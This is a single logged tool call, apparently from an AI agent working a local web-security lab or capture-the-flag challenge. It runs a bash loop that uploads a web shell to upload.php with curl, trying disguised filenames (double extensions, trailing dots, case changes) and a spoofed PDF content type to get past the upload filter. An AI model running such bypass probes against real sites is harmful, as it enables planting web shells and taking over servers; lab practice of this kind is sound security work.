# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"for fn in 'shell.php.pdf' 'shell.PDF' 'shell.php.PDF' 'shell.php. pdf' 'shell.pdphpf' 'shell.pdf.php' 'shell.php.' '.shell.php.pdf'; do\n  resp=$(curl -s -b 'PHPSESSID=jvadef3p461hbm1hnd2ovi20mj' -F \"invoice=@/tmp/shell.pdhtml;filename=$fn;type=application/pdf\" 'http://127.0.0.1:32827/upload.php' 2\u003e/dev/null)\n  echo \"$fn =\u003e $resp\"\ndone","timeout":60},"identifier":"filename_variants"}
```

